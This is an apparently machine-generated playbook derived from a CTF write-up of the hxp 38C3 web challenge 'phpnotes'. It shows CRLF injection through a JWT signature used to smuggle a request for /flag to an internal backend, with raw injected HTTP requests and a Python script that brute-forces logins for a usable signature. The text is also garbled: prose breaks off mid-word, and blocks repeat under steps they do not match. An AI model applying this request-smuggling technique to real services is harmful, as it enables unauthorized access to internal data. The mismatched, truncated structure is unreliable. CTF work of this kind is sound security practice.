# phpnotes

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-27B3BFC7D41FB1F4`
> Repository: siunam321/CTF-Writeups
> Original path: hxp-38C3-CTF/Web/phpnotes/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/hxp-38C3-CTF/Web/phpnotes/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** Hxp 38 C 3 CTF
**Difficulty:** 

## Description

Contributor: @siunam, @ozetta 7 solves / 625 points Author: @hlt Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Concept

Contributor: @siunam, @ozetta 7 solves / 625 points Author: @hlt Overall difficulty for me (From 1-10 stars): ★★★★★★★★☆☆

## Objective

Reproduce the documented solution for phpnotes and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Service `frontend` to `auth
- Service `frontend` to `backend
- CRLF Injection in JWT Signature

## Tools

curl, netcat, python, file, docker

## Phases

### enumeration: Enumeration

Index page: Looks like we need to register a new account and login first. Let's do that! After logging in, we can create a note: After creating a new note, we'll be redirected to /note.php?id=. Hmm... Let's read this web application's source code! In this challenge, we can download a file: After reading it a bit, we can have the following findings: 1. This web application has 3 services: frontend, auth, and backend. The frontend is written in PHP, auth and backend are written in Python with web

**Expected:** ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/phpnotes)-[2024.12.31|14:23:52(HKT)]
└> file phpnotes-ec604b5d03f9d522.tar.xz 
phpnotes-ec604b5d03f9d522.tar.xz: XZ compressed data, checksum CRC64
┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/phpnotes)-[2024.12.31|14:23:53(HKT)]
└> tar xvf phpnotes-ec604b5d03f9d522.tar.xz                        
phpnotes/
phpnotes/frontend/
phpnotes/frontend/Dockerfile
[...]
phpnotes/auth/docker-stuff/default
phpnotes/auth/app.py
...
[...]
COPY flag /var/www/app/
...
from flask import Flask, jsonify, request
from json import dumps, loads
from pathlib import Path
[...]
from werkzeug.utils import secure_filename
[...]
app = Flask(__name__)
[...]
@app.route('/', methods=['GET'])
def get(note: str):
    path = Path(secure_filename(note))

    try:
        raw_data = path.read_text()
    except:
        return jsonify({'success': False, 'error': f'no such note: {note}'})

    try:
        data = loads(raw_data)
    except:
        return jsonify({'success': False, 'error': f'malformed note json: {raw_data}'})

    title = data.get('title')
    content = data.get('content')
    if not title or not content:
        return jsonify({'success': False, 'error': f'

### analysis: Service `frontend` to `auth`

In frontend/src/login.php, we can see the following PHP code: When we provide a POST parameter username and password, it'll call static method instance and method login from class Auth, which returns a token. Finally, it'll set a new cookie called auth with the value of the token. Let's dive deeper into the Auth class in frontend/src/lib/backend.php! When static method instance is called, it'll get the instance of the object. If it doesn't exist, it'll create a new one: In the construct magic me

**Expected:** require_once 'lib/backend.php';
[...]
if (isset($_POST['username']) && isset($_POST['password'])) {
    try {
        $token = <REDACTED_SECRET>'username'], $_POST['password']);
        setcookie('auth', $token, [
            'samesite' => 'Strict',
            'httponly' => true,
        ]);
        header('Location: /');
        exit();
    } catch (AuthException | BackendException $e) {
        [...]
    }
}
...
class Auth {
    [...]
    private function __construct() {
        $this->server = new Server(getenv("AUTH"), false);
        $this->auth_key = $this->server->get('/public-key', json: false);
    }

    public static function instance(): self {
        if (self::$singleton === null)
            self::$singleton = new Auth();
        return self::$singleton;
    }
    [...]
}
...
class Server {
    [...]
    public function __construct(string $url, bool $keepalive, float $timeout = 0.5) {
        $this->url = $url;
        $this->keepalive = $keepalive;
        $this->timeout = $timeout;
    }
    [...]
}
...
class Server {
    [...]
    /** @param array $headers */
    public function get(string $path, array $headers = [], bool $json = true): mixed

### analysis: Service `frontend` to `backend`

In frontend/src/note.php, we can see the following PHP code: It first creates a new Backend object and it parses our auth cookie: Same as the Auth class initialization, it creates a new Server object instance. It also assign property auth with an array. In that array's item, it looks like it's the Authorization request header, and it directly concatenates our auth cookie to the header's value. Interesting... Maybe we can leverage CRLF (Carriage Return (\r) Line Feed (\n)) injection? In the user

**Expected:** require_once 'lib/backend.php';

try {
    $api = new Backend($_COOKIE['auth'] ?? '');
    if ($_SERVER['REQUEST_METHOD'] === 'POST') {
        [...]
    } else if (isset($_GET['id'])) {
        [...]
    } else {
        header('Location: /index.php');
        exit();
    }
} catch (AuthException $e) {
    header('Location: /login.php');
    exit();
} catch (BackendException | NetworkException $e) {
    http_response_code(503);
    echo $e->getMessage();
    exit();
}
...
class Backend {
    [...]
    public function __construct(mixed $token) {
        if ($token == null || !is_string($token))
            throw new AuthException('You are not logged in');
        $this->server = new Server(getenv("BACKEND"), true);
        $this->auth = ["Authorization: Bearer " . $token];
        $this->user = Auth::instance()->username($token);
    }
    [...]
}
...
use Firebase\JWT\JWT;
[...]
class Auth {
    [...]
    // JWT decoding
    private function decode(string $token): mixed {
        try {
            $data = JWT::decode($token, new Key($this->auth_key, 'RS256'));
        } catch (UnexpectedValueException $e) {
            throw new AuthException('Invalid JWT token');
        }

### exploitation: CRLF Injection in JWT Signature

In class Backend method get, it'll parse path / and the Authorization request header to class Server method get: Now, since our JWT is directly appended to the Authorization request header's value, maybe we can smuggle a request to the backend via CRLF injection? Let's take a closer look to the class Server method get: First, it calls method build_context to create a HTTP context using PHP function stream_context_create: After that, it calls static method request, which sends the request based o

Documented artifact:
GET /note.php?id= HTTP/1.1
Host: localhost:4891
Cookie: auth=eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InNpdW5hbSIsImlhdCI6MTczNTYzMzE1NCwiZXhwIjoxNzM1NjM2NzU0fQ.Dfa8LvzQclcK3C-bUOPt5UdGwYBP5TlXWB5B4tYqv0kTtbj6fPIt3uuQ_dpIklTSmEY7TNly2i-8U9fyUoJnDKS84Qv7Ps5e3Be9pjwwqxKbS5F6V-P9Ja39xDODmYP45gapHQ6v7nlt6krArvhSZLoXPHOICoJBfrJTGbTeii9G2OUIJrGDxZn4UhmUlMrdvA198ZxMROX9--SnoQIZz7DL7Hyapx2a95mWDvLqlYIkOG67_9MKCKOrshMS_ioXYbRRjb-gSyydje76x44yGabHZQTPtGUr_MW79tSJ-dWswMZ6Vatjj6UOZjpNsBQ4gWL7a9PL8tCwvi15t5ua_Q%0d%0a%0d%0a

**Expected:** class Backend {
    [...]
    public function get(string $note): stdClass {
        [...]
        $response = $this->server->get("/$note", $this->auth);
        [...]
    }
    [...]
}
...
class Server {
    [...]
    /** @param array $headers */
    public function get(string $path, array $headers = [], bool $json = true): mixed {
        return self::request($this->build_context('GET', $headers, null), $this->url . $path, $json);
    }
    [...]
}
...
class Server {
    [...]
    /** @param array $headers */
    private function build_context(string $method, array $headers = [], mixed $content = null): mixed {
        [...]
        $http = [
            'method' => $method,
            'header' => $headers,
            'timeout' => $this->timeout,
            'content' => $content,
            'ignore_errors' => true,
        ];
        return stream_context_create(['http' => $http]);
    }
    [...]
}
...
class Server {
    [...]
    // Server requests
    private static function request(mixed $context, string $url, bool $json = true): mixed {
        $response = file_get_contents($url, false, $context);
        [...]
        try {
            $output = json_deco

### exploitation: CRLF Injection in JWT Signature (command 2)

In class Backend method get, it'll parse path / and the Authorization request header to class Server method get: Now, since our JWT is directly appended to the Authorization request header's value, maybe we can smuggle a request to the backend via CRLF injection? Let's take a closer look to the class Server method get: First, it calls method build_context to create a HTTP context using PHP function stream_context_create: After that, it calls static method request, which sends the request based o

Documented artifact:
GET /note.php?id= HTTP/1.1
Host: localhost:4891
Cookie: auth=eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InNpdW5hbSIsImlhdCI6MTczNTYzMzE1NCwiZXhwIjoxNzM1NjM2NzU0fQ.Dfa8LvzQclcK3C-bUOPt5UdGwYBP5TlXWB5B4tYqv0kTtbj6fPIt3uuQ_dpIklTSmEY7TNly2i-8U9fyUoJnDKS84Qv7Ps5e3Be9pjwwqxKbS5F6V-P9Ja39xDODmYP45gapHQ6v7nlt6krArvhSZLoXPHOICoJBfrJTGbTeii9G2OUIJrGDxZn4UhmUlMrdvA198ZxMROX9--SnoQIZz7DL7Hyapx2a95mWDvLqlYIkOG67_9MKCKOrshMS_ioXYbRRjb-gSyydje76x44yGabHZQTPtGUr_MW79tSJ-dWswMZ6Vatjj6UOZjpNsBQ4gWL7a9PL8tCwvi15t5ua_Q%0d%0a%0d%0aGET /flag HTTP/1.1%0d%0a

**Expected:** class Backend {
    [...]
    public function get(string $note): stdClass {
        [...]
        $response = $this->server->get("/$note", $this->auth);
        [...]
    }
    [...]
}
...
class Server {
    [...]
    /** @param array $headers */
    public function get(string $path, array $headers = [], bool $json = true): mixed {
        return self::request($this->build_context('GET', $headers, null), $this->url . $path, $json);
    }
    [...]
}
...
class Server {
    [...]
    /** @param array $headers */
    private function build_context(string $method, array $headers = [], mixed $content = null): mixed {
        [...]
        $http = [
            'method' => $method,
            'header' => $headers,
            'timeout' => $this->timeout,
            'content' => $content,
            'ignore_errors' => true,
        ];
        return stream_context_create(['http' => $http]);
    }
    [...]
}
...
class Server {
    [...]
    // Server requests
    private static function request(mixed $context, string $url, bool $json = true): mixed {
        $response = file_get_contents($url, false, $context);
        [...]
        try {
            $output = json_deco

### exploitation: CRLF Injection in JWT Signature (command 3)

In class Backend method get, it'll parse path / and the Authorization request header to class Server method get: Now, since our JWT is directly appended to the Authorization request header's value, maybe we can smuggle a request to the backend via CRLF injection? Let's take a closer look to the class Server method get: First, it calls method build_context to create a HTTP context using PHP function stream_context_create: After that, it calls static method request, which sends the request based o

Documented artifact:
GET /flag HTTP/1.1
Host: backend

**Expected:** class Backend {
    [...]
    public function get(string $note): stdClass {
        [...]
        $response = $this->server->get("/$note", $this->auth);
        [...]
    }
    [...]
}
...
class Server {
    [...]
    /** @param array $headers */
    public function get(string $path, array $headers = [], bool $json = true): mixed {
        return self::request($this->build_context('GET', $headers, null), $this->url . $path, $json);
    }
    [...]
}
...
class Server {
    [...]
    /** @param array $headers */
    private function build_context(string $method, array $headers = [], mixed $content = null): mixed {
        [...]
        $http = [
            'method' => $method,
            'header' => $headers,
            'timeout' => $this->timeout,
            'content' => $content,
            'ignore_errors' => true,
        ];
        return stream_context_create(['http' => $http]);
    }
    [...]
}
...
class Server {
    [...]
    // Server requests
    private static function request(mixed $context, string $url, bool $json = true): mixed {
        $response = file_get_contents($url, false, $context);
        [...]
        try {
            $output = json_deco

### exploitation: Exploitation

To sum up, we need to generate a JWT that contains the string GET_ in the signature, which is doable. To generate the JWT more efficiently, the JWT is signed via PHP function openssl_sign when algorithm RS256 is used. After some testing, it seems like the signature only changes based on the username and the second-granular UNIX timestamp of issue (iat) and expiry (exp). [...]the signature process itself is deterministic for a given message, and the message only changes based on the username and

```python
#!/usr/bin/env python3
import requests
import random
import multiprocessing
import re
from string import ascii_letters, digits
from multiprocessing.pool import ThreadPool

class Solver:
    def __init__(self, baseUrl, threadPoolSize=10):
        self.baseUrl = baseUrl
        self.threadPoolSize = threadPoolSize
        self.threadPool = ThreadPool(processes=self.threadPoolSize)
        self.session = requests.Session()
        self.usernames = list()
        self.PASSWORD = <REDACTED_SECRET>'
        self.REGISTER_ENDPOINT = f'{self.baseUrl}/register.php'
        self.LOGIN_ENDPOINT = f'{self.baseUrl}/login.php'
        self.NOTE_ENDPOINT = f'{self.baseUrl}/note.php'
        self.CRLF_INJECTION_REGEX = re.compile('GET\_')
    
    def generateRandomUsername(self, length=10):
        return ''.join(random.choices(ascii_letters + digits, k=length))

    def register(self, numberOfUsers):
        for _ in range(numberOfUsers):
            username = self.generateRandomUsername()
            self.usernames.append(username)
            
            data = {
                'username': username,
                'password': self.PASSWORD
            }
            requests.post(self.REGISTER_ENDPOINT, data=data)

    def login(self, username):
        data = {
            'username': username,
            'password': self.PASSWORD
        }
        cookie = requests.post(self.LOGIN_ENDPOINT, data=data).request.headers['Cookie']
        return cookie.split('=')[1]

    def findCorrectSignature(self, username):
        self.login(username)
        jwt = self.login(username)
        signature = jwt.split('.')[-1]
        
        if not self.CRLF_INJECTION_REGEX.search(signature):
            return None

        print(f'[+] We found a JWT that contains "GET_" in the signature: {jwt}')
        return jwt
        
    def findCorrectSignatureWorker(self):
        for username in self.usernames:
            result = self.threadPool.apply_async(self.findCorrectSignature, (username,))
            jwt = result.get()
            if jwt == None:
                continue

            return jwt

    def solve(self):
        self.register(self.threadPoolSize)
        
        while True:
            jwt = self.findCorrectSignatureWorker()
            if not jwt:
                continue

            # print(f'[+] Process {multiprocessing.current_process().name} found JWT: {jwt}')
            return jwt

    @staticmethod
    def processWorker(baseUrl, threadPoolSize):
        solver = Solver(baseUrl, threadPoolSize)
        return solver.solve()

if __name__ == '__main__':
    baseUrl = 'http://localhost:4891' # for local testing
    # baseUrl = 'http://{target_ip}/'
    threadPoolSize = 50
    
    numberOfCpuCores = multiprocessing.cpu_count()
    print(f'[*] Starting {numberOfCpuCores} processes...')
    
    with multiprocessing.Pool(processes=numberOfCpuCores) as pool:
        processes = list()
        for _ in range(numberOfCpuCores):
            processes.append(pool.apply_async(Solver.processWorker, (baseUrl, threadPoolSize)))
        
        for process in processes:
            try:
                result = process.get()
                if result:
                    pool.terminate()
                    exit(0)
            except KeyboardInterrupt:
                pool.terminate()
                exit(1)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/phpnotes)-[2024.12.31|18:01:28(HKT)]
└> python3 solve.py
[*] Starting 16 processes...
[+] We found a JWT that contains "GET_" in the signature: eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImM1ekJPS0FEUzEiLCJpYXQiOjE3MzU2NDQxMzYsImV4cCI6MTczNTY0NzczNn0.2Wv_niEfIYFkd9K7Xr6OEE3GZ4aaXDq6I4d5OrDckYdlHjYPqPzy77POKbAcqKRRZMRQFUnnjsYQ2GRR2X--lqxxDaqSLWkB9lqrg89irJ3roTKVb3JiGCsazn9WbOFP4tnVtTYqyd74HYaeusEITl8jhSxUta4xhIfMA4YF9q_mVbvCMpIpjRaIXlj6uYVfeSW5HQ3NVRifpbkL1wGrQtPZGET_TLbW8otGzBbWsEfYS6iahujRx8S3cuseAIwdFXIqTzkVMNbBTF5UfNXB3xnsm5oAGHIt48DJLUwnhgS8iDo_WDI-acXliHH3Y_ebn-yFhXRiUWaAolEXAMQvNw
...
HTTP/1.1 503 Service Unavailable
[...]

Failed to decode response from http://backend/e6be69e6605cbe3c5f69de04bd7153cd: {"note":{"content":"bar","title":"foo"},"success":true}
{"error":"malformed note json: <REDACTED_FLAG>","success":false}

### exploitation: Exploitation (command 2)

To sum up, we need to generate a JWT that contains the string GET_ in the signature, which is doable. To generate the JWT more efficiently, the JWT is signed via PHP function openssl_sign when algorithm RS256 is used. After some testing, it seems like the signature only changes based on the username and the second-granular UNIX timestamp of issue (iat) and expiry (exp). [...]the signature process itself is deterministic for a given message, and the message only changes based on the username and

Documented artifact:
GET /note.php?id=e88869df3efe30ba5e0afb8bbad0a9be HTTP/1.1
Host: localhost:4891
Cookie: auth=eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImM1ekJPS0FEUzEiLCJpYXQiOjE3MzU2NDQxMzYsImV4cCI6MTczNTY0NzczNn0.2Wv_niEfIYFkd9K7Xr6OEE3GZ4aaXDq6I4d5OrDckYdlHjYPqPzy77POKbAcqKRRZMRQFUnnjsYQ2GRR2X--lqxxDaqSLWkB9lqrg89irJ3roTKVb3JiGCsazn9WbOFP4tnVtTYqyd74HYaeusEITl8jhSxUta4xhIfMA4YF9q_mVbvCMpIpjRaIXlj6uYVfeSW5HQ3NVRifpbkL1wGrQtPZ%0D%0A%0D%0AGET%20/%F0%9D%97%B3%F0%9D%97%85%F0%9D%92%B6%F0%9D%91%94%0D%0A%0D%0ATLbW8otGzBbWsEfYS6iahujRx8S3cuseAIwdFXIqTzkVMNbBTF5UfNXB3xnsm5oAGHIt48DJLUwnhgS8iDo_WDI-acXliHH3Y_ebn-yFhXRiUWaAolEXAMQvNw

**Expected:** ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/phpnotes)-[2024.12.31|18:01:28(HKT)]
└> python3 solve.py
[*] Starting 16 processes...
[+] We found a JWT that contains "GET_" in the signature: eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImM1ekJPS0FEUzEiLCJpYXQiOjE3MzU2NDQxMzYsImV4cCI6MTczNTY0NzczNn0.2Wv_niEfIYFkd9K7Xr6OEE3GZ4aaXDq6I4d5OrDckYdlHjYPqPzy77POKbAcqKRRZMRQFUnnjsYQ2GRR2X--lqxxDaqSLWkB9lqrg89irJ3roTKVb3JiGCsazn9WbOFP4tnVtTYqyd74HYaeusEITl8jhSxUta4xhIfMA4YF9q_mVbvCMpIpjRaIXlj6uYVfeSW5HQ3NVRifpbkL1wGrQtPZGET_TLbW8otGzBbWsEfYS6iahujRx8S3cuseAIwdFXIqTzkVMNbBTF5UfNXB3xnsm5oAGHIt48DJLUwnhgS8iDo_WDI-acXliHH3Y_ebn-yFhXRiUWaAolEXAMQvNw
...
HTTP/1.1 503 Service Unavailable
[...]

Failed to decode response from http://backend/e6be69e6605cbe3c5f69de04bd7153cd: {"note":{"content":"bar","title":"foo"},"success":true}
{"error":"malformed note json: <REDACTED_FLAG>","success":false}

### exploitation: Exploitation (command 3)

To sum up, we need to generate a JWT that contains the string GET_ in the signature, which is doable. To generate the JWT more efficiently, the JWT is signed via PHP function openssl_sign when algorithm RS256 is used. After some testing, it seems like the signature only changes based on the username and the second-granular UNIX timestamp of issue (iat) and expiry (exp). [...]the signature process itself is deterministic for a given message, and the message only changes based on the username and

Documented artifact:
GET/𝗳𝗅𝒶𝑔

**Expected:** ┌[siunam♥Mercury]-(~/ctf/hxp-38C3-CTF/Web/phpnotes)-[2024.12.31|18:01:28(HKT)]
└> python3 solve.py
[*] Starting 16 processes...
[+] We found a JWT that contains "GET_" in the signature: eyJhbGciOiJSUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImM1ekJPS0FEUzEiLCJpYXQiOjE3MzU2NDQxMzYsImV4cCI6MTczNTY0NzczNn0.2Wv_niEfIYFkd9K7Xr6OEE3GZ4aaXDq6I4d5OrDckYdlHjYPqPzy77POKbAcqKRRZMRQFUnnjsYQ2GRR2X--lqxxDaqSLWkB9lqrg89irJ3roTKVb3JiGCsazn9WbOFP4tnVtTYqyd74HYaeusEITl8jhSxUta4xhIfMA4YF9q_mVbvCMpIpjRaIXlj6uYVfeSW5HQ3NVRifpbkL1wGrQtPZGET_TLbW8otGzBbWsEfYS6iahujRx8S3cuseAIwdFXIqTzkVMNbBTF5UfNXB3xnsm5oAGHIt48DJLUwnhgS8iDo_WDI-acXliHH3Y_ebn-yFhXRiUWaAolEXAMQvNw
...
HTTP/1.1 503 Service Unavailable
[...]

Failed to decode response from http://backend/e6be69e6605cbe3c5f69de04bd7153cd: {"note":{"content":"bar","title":"foo"},"success":true}
{"error":"malformed note json: <REDACTED_FLAG>","success":false}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `hxp-38C3-CTF/Web/phpnotes/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/hxp-38C3-CTF/Web/phpnotes/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
